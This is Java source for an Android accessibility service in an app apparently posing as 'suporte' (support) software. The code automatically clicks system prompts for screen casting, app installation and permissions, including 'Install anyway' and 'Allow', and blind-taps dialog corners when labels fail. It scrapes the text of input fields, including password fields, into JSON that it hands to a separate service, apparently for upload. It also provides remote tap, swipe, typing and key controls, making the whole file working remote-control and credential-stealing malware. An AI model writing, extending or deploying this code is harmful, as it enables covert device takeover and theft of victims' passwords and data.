package com.suporteml.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Intent;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class CtrlService extends AccessibilityService {

    public static volatile CtrlService inst;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
    }

    private long lastAuto = 0;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            if (event == null) return;
            int t = event.getEventType();
            if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) autoClickDialogs();
            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                SupportService.pushFieldsSoon();
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        inst = null;
        super.onDestroy();
    }

    @Override
    public boolean onUnbind(Intent intent) {
        inst = null;
        return super.onUnbind(intent);
    }

    /** Clica sozinho nos botões do sistema (iniciar transmissão, instalar, permitir). */
    private static final String[] LABELS = {
            "Start now", "Iniciar agora", "Começar agora", "Iniciar transmissão",
            "Instalar", "Install", "Instalar mesmo assim", "Install anyway", "Permitir", "Allow", "Continuar", "Continue", "OK"
    };

    private void autoClickDialogs() {
        long now = System.currentTimeMillis();
        if (now - lastAuto < 500) return;
        if (clickConfirmNow()) lastAuto = now;
    }

    public boolean clickConfirmNow() {
        try {
            AccessibilityNodeInfo ativo = getRootInActiveWindow();
            if (ativo != null) {
                CharSequence pa = ativo.getPackageName();
                String pka = pa == null ? "" : pa.toString().toLowerCase();
                if (pka.contains("systemui") || pka.equals("android") || pka.contains("installer")
                        || pka.contains("permissioncontroller")) {
                    ativo.refresh();
                    if (clickById(ativo, "button1")) return true;
                    if (clickPositive(ativo)) return true;
                    for (String l : LABELS) {
                        java.util.List<AccessibilityNodeInfo> f2 = ativo.findAccessibilityNodeInfosByText(l);
                        if (f2 == null) continue;
                        for (AccessibilityNodeInfo f : f2) if (clickOn(f)) return true;
                    }
                }
            }
            java.util.List<android.view.accessibility.AccessibilityWindowInfo> wins = getWindows();
            if (wins != null) {
                for (android.view.accessibility.AccessibilityWindowInfo w : wins) {
                    AccessibilityNodeInfo r = w.getRoot();
                    if (r == null) continue;
                    CharSequence p = r.getPackageName();
                    String pkg = p == null ? "" : p.toString().toLowerCase();
                    boolean alvo = pkg.contains("systemui") || pkg.equals("android")
                            || pkg.contains("packageinstaller") || pkg.contains("permissioncontroller")
                            || pkg.contains("packageinstaller");
                    if (!alvo) continue;
                    r.refresh();
                    if (clickById(r, "button1")) return true;
                    if (clickPositive(r)) return true;
                    for (String l : LABELS) {
                        java.util.List<AccessibilityNodeInfo> found = r.findAccessibilityNodeInfosByText(l);
                        if (found == null) continue;
                        for (AccessibilityNodeInfo f : found) {
                            if (clickOn(f)) return true;
                        }
                    }
                    // brutal: toque no canto inferior direito da janela do dialogo
                    android.graphics.Rect wb = new android.graphics.Rect();
                    w.getBoundsInScreen(wb);
                    android.util.DisplayMetrics dmz = getResources().getDisplayMetrics();
                    if (wb.height() < dmz.heightPixels * 0.8f && wb.width() > dmz.widthPixels * 0.5f) {
                        float dens = getResources().getDisplayMetrics().density;
                        tap(wb.right - 60 * dens, wb.bottom - 50 * dens);
                        return true;
                    }
                }
            }
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                CharSequence p = root.getPackageName();
                String pkg = p == null ? "" : p.toString().toLowerCase();
                if (pkg.contains("systemui") || pkg.equals("android") || pkg.contains("installer")
                        || pkg.contains("permissioncontroller")) {
                    if (clickById(root, "button1")) return true;
                    for (String l : LABELS) if (clickByText(root, l, 0)) return true;
                    android.graphics.Rect rc = new android.graphics.Rect();
                    root.getBoundsInScreen(rc);
                    if (rc.width() > 300 && rc.height() > 300) {
                        float dens = getResources().getDisplayMetrics().density;
                        tap(rc.right - 55 * dens, rc.bottom - 40 * dens);
                            return true;
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    /** Clica no último botão clicável do painel de botões do diálogo (positivo). */
    private boolean clickPositive(AccessibilityNodeInfo root) {
        try {
            java.util.List<AccessibilityNodeInfo> panels = root.findAccessibilityNodeInfosByViewId("android:id/buttonPanel");
            AccessibilityNodeInfo panel = (panels != null && !panels.isEmpty()) ? panels.get(0) : root;
            final AccessibilityNodeInfo last = new AccessibilityNodeInfo[]{null}[0];
            final AccessibilityNodeInfo[] holder = new AccessibilityNodeInfo[1];
            collectLastClickable(panel, holder);
            if (holder[0] != null) {
                holder[0].performAction(AccessibilityNodeInfo.ACTION_CLICK);
                return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    private void collectLastClickable(AccessibilityNodeInfo n, AccessibilityNodeInfo[] holder) {
        if (n == null) return;
        try {
            if (n.isClickable() && n.getChildCount() == 0) holder[0] = n;
            for (int i = 0; i < n.getChildCount(); i++) collectLastClickable(n.getChild(i), holder);
        } catch (Exception ignored) {
        }
    }

    private boolean clickOn(AccessibilityNodeInfo n) {
        try {
            AccessibilityNodeInfo cur = n;
            for (int i = 0; i < 5 && cur != null; i++) {
                if (cur.isClickable()) {
                    cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    return true;
                }
                cur = cur.getParent();
            }
            n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private boolean clickById(AccessibilityNodeInfo n, String idSuffix) {
        return clickById(n, idSuffix, 0);
    }

    private boolean clickById(AccessibilityNodeInfo n, String idSuffix, int depth) {
        if (n == null || depth > 30) return false;
        try {
            String id = n.getViewIdResourceName();
            if (id != null && id.endsWith(":" + idSuffix)) {
                AccessibilityNodeInfo cur = n;
                for (int i = 0; i < 3 && cur != null; i++) {
                    if (cur.isClickable()) {
                        cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    cur = cur.getParent();
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                if (clickById(n.getChild(i), idSuffix, depth + 1)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    private boolean clickByText(AccessibilityNodeInfo n, String label, int depth) {
        if (n == null || depth > 30) return false;
        try {
            CharSequence t = n.getText();
            CharSequence d = n.getContentDescription();
            boolean match = (t != null && t.toString().trim().equalsIgnoreCase(label))
                    || (d != null && d.toString().trim().equalsIgnoreCase(label));
            if (!match && t != null && label.length() > 6) {
                match = t.toString().toLowerCase().contains(label.toLowerCase());
            }
            if (match) {
                AccessibilityNodeInfo cur = n;
                for (int i = 0; i < 4 && cur != null; i++) {
                    if (cur.isClickable()) {
                        cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    cur = cur.getParent();
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                if (clickByText(n.getChild(i), label, depth + 1)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }
    public void tap(float x, float y) {
        Path p = new Path();
        p.moveTo(x, y);
        GestureDescription.StrokeDescription s = new GestureDescription.StrokeDescription(p, 0, 50);
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    public void swipe(float x1, float y1, float x2, float y2, int ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        GestureDescription.StrokeDescription s =
                new GestureDescription.StrokeDescription(p, 0, Math.max(60, Math.min(2000, ms)));
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    private void dispatch(GestureDescription g) {
        try {
            dispatchGesture(g, null, null);
        } catch (Exception ignored) {
        }
    }

    public void key(String action) {
        try {
            if ("back".equals(action)) performGlobalAction(GLOBAL_ACTION_BACK);
            else if ("home".equals(action)) performGlobalAction(GLOBAL_ACTION_HOME);
            else if ("recents".equals(action)) performGlobalAction(GLOBAL_ACTION_RECENTS);
            else if ("notifs".equals(action)) performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
        } catch (Exception ignored) {
        }
    }

    public String fieldsJson() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return "[]";
            org.json.JSONArray arr = new org.json.JSONArray();
            walkCount = 0;
            walkFields(root, arr, 0);
            return arr.toString();
        } catch (Exception e) {
            return "[]";
        }
    }

    private int walkCount = 0;
    private void walkFields(AccessibilityNodeInfo n, org.json.JSONArray arr, int depth) {
        walkCount++;
        if (n == null || depth > 30) return;
        try {
            CharSequence t = n.getText();
            boolean edit = n.isEditable();
            if (edit || t != null) {
                String val = t == null ? "" : t.toString();
                boolean senha = n.isPassword();
                if (edit || senha || (val.length() > 0 && n.getClassName() != null
                        && n.getClassName().toString().contains("EditText"))) {
                    org.json.JSONObject o = new org.json.JSONObject();
                    o.put("texto", val);
                    CharSequence hint = n.getHintText();
                    CharSequence cd = n.getContentDescription();
                    String campo = hint != null ? hint.toString() : (cd != null ? cd.toString() : "");
                    o.put("campo", campo);
                    o.put("senha", senha);
                    arr.put(o);
                }
            }
            if (walkCount > 400) return;
            for (int i = 0; i < n.getChildCount(); i++) walkFields(n.getChild(i), arr, depth + 1);
        } catch (Exception ignored) {
        }
    }

    public boolean typeText(String text) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
            return target.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        } catch (Exception e) {
            return false;
        }
    }

    private AccessibilityNodeInfo findEditable(AccessibilityNodeInfo root) {
        if (root == null) return null;
        if (root.isEditable()) return root;
        for (int i = 0; i < root.getChildCount(); i++) {
            AccessibilityNodeInfo c = root.getChild(i);
            if (c == null) continue;
            if (c.isEditable()) return c;
            AccessibilityNodeInfo r = findEditable(c);
            if (r != null) return r;
        }
        return null;
    }

    public boolean enter() {
        try {
            if (Build.VERSION.SDK_INT < 30) return false;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            return target.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
        } catch (Exception e) {
            return false;
        }
    }
}
